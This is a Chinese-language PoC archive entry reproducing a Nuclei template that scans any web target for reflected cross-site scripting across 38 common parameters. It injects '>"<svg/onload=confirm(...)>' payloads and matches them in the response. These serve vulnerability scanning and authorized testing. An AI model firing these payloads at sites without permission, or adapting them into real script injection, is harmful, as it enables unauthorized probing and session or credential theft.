---
title: 'top-xss-params: Top 38 Parameters - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: top-xss-params
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/top-xss-params.yaml
biupoc_url: https://poc.biu.life/ti/V5fBq772LRCJJl5qT-hN_NOfqUNN6scMspk_EamFk5JOn4CLU4pQgXtZWhCpaDZzyLjXE00LvNjlDnLn3oF3Jc2GsblG_0ubpNFkDw
references:
- https://s4e.io/tools/top-38-parameters-xss-vulnerability-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/1030
- https://www.scribd.com/document/750003702/nykaa
---

# top-xss-params: Top 38 Parameters - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/V5fBq772LRCJJl5qT-hN_NOfqUNN6scMspk_EamFk5JOn4CLU4pQgXtZWhCpaDZzyLjXE00LvNjlDnLn3oF3Jc2GsblG_0ubpNFkDw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：top-xss-params
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cross-site scripting was discovered via a search for reflected parameter values in the server response via GET-requests.

## PoC

```yaml
id: top-xss-params

info:
  name: Top 38 Parameters - Cross-Site Scripting
  author: foulenzer,geeknik
  severity: high
  description: Cross-site scripting was discovered via a search for reflected parameter values in the server response via GET-requests.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 3
    parameters: q,s,search,id,action,keyword,query,page,keywords,url,view,cat,name,key,p,month,page_id,password,terms,token,type,unsubscribe_token,api,api_key,begindate,callback,categoryid,csrf_token,email,emailto,enddate,immagine,item,jsonp,l,lang,list_type,year
  tags: xss,generic,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?q=%27%3E%22%3Csvg%2Fonload=confirm%28%27q%27%29%3E&s=%27%3E%22%3Csvg%2Fonload=confirm%28%27s%27%29%3E&search=%27%3E%22%3Csvg%2Fonload=confirm%28%27search%27%29%3E&id=%27%3E%22%3Csvg%2Fonload=confirm%28%27id%27%29%3E&action=%27%3E%22%3Csvg%2Fonload=confirm%28%27action%27%29%3E&keyword=%27%3E%22%3Csvg%2Fonload=confirm%28%27keyword%27%29%3E&query=%27%3E%22%3Csvg%2Fonload=confirm%28%27query%27%29%3E&page=%27%3E%22%3Csvg%2Fonload=confirm%28%27page%27%29%3E&keywords=%27%3E%22%3Csvg%2Fonload=confirm%28%27keywords%27%29%3E&url=%27%3E%22%3Csvg%2Fonload=confirm%28%27url%27%29%3E&view=%27%3E%22%3Csvg%2Fonload=confirm%28%27view%27%29%3E&cat=%27%3E%22%3Csvg%2Fonload=confirm%28%27cat%27%29%3E&name=%27%3E%22%3Csvg%2Fonload=confirm%28%27name%27%29%3E&key=%27%3E%22%3Csvg%2Fonload=confirm%28%27key%27%29%3E&p=%27%3E%22%3Csvg%2Fonload=confirm%28%27p%27%29%3E"
      - "{{BaseURL}}/?api=%27%3E%22%3Csvg%2Fonload=confirm%28%27api%27%29%3E&api_key=%27%3E%22%3Csvg%2Fonload=confirm%28%27api_key%27%29%3E&begindate=%27%3E%22%3Csvg%2Fonload=confirm%28%27begindate%27%29%3E&callback=%27%3E%22%3Csvg%2Fonload=confirm%28%27callback%27%29%3E&categoryid=%27%3E%22%3Csvg%2Fonload=confirm%28%27categoryid%27%29%3E&csrf_token=%27%3E%22%3Csvg%2Fonload=confirm%28%27csrf_token%27%29%3E&email=%27%3E%22%3Csvg%2Fonload=confirm%28%27email%27%29%3E&emailto=%27%3E%22%3Csvg%2Fonload=confirm%28%27emailto%27%29%3E&enddate=%27%3E%22%3Csvg%2Fonload=confirm%28%27enddate%27%29%3E&immagine=%27%3E%22%3Csvg%2Fonload=confirm%28%27immagine%27%29%3E&item=%27%3E%22%3Csvg%2Fonload=confirm%28%27item%27%29%3E&jsonp=%27%3E%22%3Csvg%2Fonload=confirm%28%27jsonp%27%29%3E&l=%27%3E%22%3Csvg%2Fonload=confirm%28%27l%27%29%3E&lang=%27%3E%22%3Csvg%2Fonload=confirm%28%27lang%27%29%3E&list_type=%27%3E%22%3Csvg%2Fonload=confirm%28%27list_type%27%29%3E"
      - "{{BaseURL}}/?month=%27%3E%22%3Csvg%2Fonload=confirm%28%27month%27%29%3E&page_id=%27%3E%22%3Csvg%2Fonload=confirm%28%27page_id%27%29%3E&password=%27%3E%22%3Csvg%2Fonload=confirm%28%27password%27%29%3E&terms=%27%3E%22%3Csvg%2Fonload=confirm%28%27terms%27%29%3E&token=%27%3E%22%3Csvg%2Fonload=confirm%28%27token%27%29%3E&type=%27%3E%22%3Csvg%2Fonload=confirm%28%27type%27%29%3E&unsubscribe_token=%27%3E%22%3Csvg%2Fonload=confirm%28%27unsubscribe_token%27%29%3E&year=%27%3E%22%3Csvg%2Fonload=confirm%28%27year%27%29%3E"

    host-redirects: true
    max-redirects: 1

    matchers-condition: and
    matchers:
      - type: word
        part: body
        condition: or
        words:
          - "'>\"<svg/onload=confirm('q')>"
          - "'>\"<svg/onload=confirm('s')>"
          - "'>\"<svg/onload=confirm('search')>"
          - "'>\"<svg/onload=confirm('id')>"
          - "'>\"<svg/onload=confirm('action')>"
          - "'>\"<svg/onload=confirm('keyword')>"
          - "'>\"<svg/onload=confirm('query')>"
          - "'>\"<svg/onload=confirm('page')>"
          - "'>\"<svg/onload=confirm('keywords')>"
          - "'>\"<svg/onload=confirm('url')>"
          - "'>\"<svg/onload=confirm('view')>"
          - "'>\"<svg/onload=confirm('cat')>"
          - "'>\"<svg/onload=confirm('name')>"
          - "'>\"<svg/onload=confirm('key')>"
          - "'>\"<svg/onload=confirm('p')>"
          - "'>\"<svg/onload=confirm('month')>"
          - "'>\"<svg/onload=confirm('page_id')>"
          - "'>\"<svg/onload=confirm('password')>"
          - "'>\"<svg/onload=confirm('terms')>"
          - "'>\"<svg/onload=confirm('token')>"
          - "'>\"<svg/onload=confirm('type')>"
          - "'>\"<svg/onload=confirm('unsubscribe_token')>"
          - "'>\"<svg/onload=confirm('api')>"
          - "'>\"<svg/onload=confirm('api_key')>"
          - "'>\"<svg/onload=confirm('begindate')>"
          - "'>\"<svg/onload=confirm('callback')>"
          - "'>\"<svg/onload=confirm('categoryid')>"
          - "'>\"<svg/onload=confirm('csrf_token')>"
          - "'>\"<svg/onload=confirm('email')>"
          - "'>\"<svg/onload=confirm('emailto')>"
          - "'>\"<svg/onload=confirm('enddate')>"
          - "'>\"<svg/onload=confirm('immagine')>"
          - "'>\"<svg/onload=confirm('item')>"
          - "'>\"<svg/onload=confirm('jsonp')>"
          - "'>\"<svg/onload=confirm('l')>"
          - "'>\"<svg/onload=confirm('lang')>"
          - "'>\"<svg/onload=confirm('list_type')>"
          - "'>\"<svg/onload=confirm('year')>"

      - type: word
        part: header
        words:
          - "text/html"

      - type: word
        part: body
        condition: or
        negative: true
        words:
          - "<title>Access Denied</title>"
          - "You don't have permission to access"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022064107611b809e87ad370470e9311aa8aa1db2b58db60bf3a594e2b323d3462f9022100eac203e1719574834cdd10a283e23885aec468f812c1ba93e13f69c29c3b785c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_top-xss-params-top-38-parameters-cross-site-scripting.yaml`](../../pocs/2025/2025_top-xss-params-top-38-parameters-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/top-xss-params.yaml
- https://s4e.io/tools/top-38-parameters-xss-vulnerability-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/1030
- https://www.scribd.com/document/750003702/nykaa
